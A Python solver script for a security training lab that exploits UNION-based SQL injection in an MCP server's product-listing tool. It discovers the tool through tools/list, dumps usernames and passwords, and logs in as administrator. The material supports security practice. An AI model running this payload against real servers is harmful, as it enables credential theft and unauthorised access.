"""
LAB— SQL injection in an MCP server tool

Goal: retrieve the administrator password via the shop's MCP tool and
authenticate as administrator.

Vulnerability: the tool that lists products by category inserts the string
parameter "category" into the SQL query without sanitization, making it
vulnerable to UNION-based SQL injection. The tool is discovered dynamically
via tools/list by looking for the 'category' parameter in the schema.
"""

import argparse
import json
import sys

import requests
from mcp_common_functions import lab_status, parse_mcp, rpc_initialize, rpc_tools_call, rpc_tools_list, tool_text, web_login

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def mcp(session, base, body):
    """Send a JSON-RPC request to the /mcp endpoint."""
    resp = session.post(base + "/mcp", headers=MCP_HEADERS, data=json.dumps(body))
    return resp, parse_mcp(resp)

def find_tool(tools, keywords, required_params=None):
    """Select the best matching tool from tools/list by keywords and required parameters."""
    keywords = [k.lower() for k in keywords]
    required_params = required_params or []
    candidates = []
    for t in tools:
        name = (t.get("name") or "").lower()
        desc = (t.get("description") or "").lower()
        schema_params = set(
            (t.get("inputSchema") or {}).get("properties", {}).keys()
        )
        if required_params and not set(required_params).issubset(schema_params):
            continue
        score = sum(2 for kw in keywords if kw in name) + sum(
            1 for kw in keywords if kw in desc
        )
        if score > 0 or (required_params and not keywords):
            candidates.append((score, t["name"]))
    if not candidates:
        raise RuntimeError(
            f"No tool found for keywords={keywords} required_params={required_params}"
        )
    candidates.sort(key=lambda c: c[0], reverse=True)
    best_score = candidates[0][0]
    best = sorted(name for score, name in candidates if score == best_score)
    if len(best) > 1:
        print(f"    [!] Multiple candidates ({best}), selected '{best[0]}'")
    return best[0]


UNION_PAYLOAD = "Gifts' UNION SELECT username, password FROM users--"


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 1 - SQLi in MCP tool")
    ap.add_argument(
        "url", help="Lab base URL, e.g. https://<id>.web-security-academy.net"
    )
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Step 1: initialize handshake.
    _, init = mcp(s, base, rpc_initialize())
    srv = init.get("result", {}).get("serverInfo", {})
    print(f"[*] Initialize MCP: {srv.get('name')} v{srv.get('version')}")

    # Step 2: tool enumeration and dynamic target discovery.
    _, tools_resp = mcp(s, base, rpc_tools_list())
    tools = tools_resp.get("result", {}).get("tools", [])
    names = [t["name"] for t in tools]
    target_tool = find_tool(tools, ["list", "product"], required_params=["category"])
    print(f"[*] Target tool: '{target_tool}' (exposed: {names})")

    # Step 3: UNION SQL injection on the 'category' argument.
    print(f"[*] UNION payload on {target_tool}.category: {UNION_PAYLOAD}")
    _, res = mcp(
        s, base, rpc_tools_call(target_tool, {"category": UNION_PAYLOAD}, rid=7)
    )

    # Filter results to isolate credentials and exclude product descriptions.
    rows = json.loads(tool_text(res))
    creds = {}
    for r in rows:
        if not (isinstance(r, dict) and "name" in r and "description" in r):
            continue
        pw = r["description"]
        if pw and len(pw) < 40 and not any(c.isspace() for c in pw):
            creds[r["name"]] = pw

    admin_pw = creds.get("administrator")
    print("[+] Extracted credentials:")
    for u, p in creds.items():
        tag = "  [target]" if u == "administrator" else ""
        print(f"    {u:15} : {p}{tag}")

    if not admin_pw:
        print("[!] Administrator password not found.")
        sys.exit(1)

    # Step 4: web login as administrator to complete the lab.
    web_login(s, base, "administrator", admin_pw)
    status = lab_status(s, base)
    if status == "solved":
        print("[+] Administrator login succeeded -> LAB 1 SOLVED")
    else:
        print(f"[!] Login performed, lab status: {status}")


if __name__ == "__main__":
    main()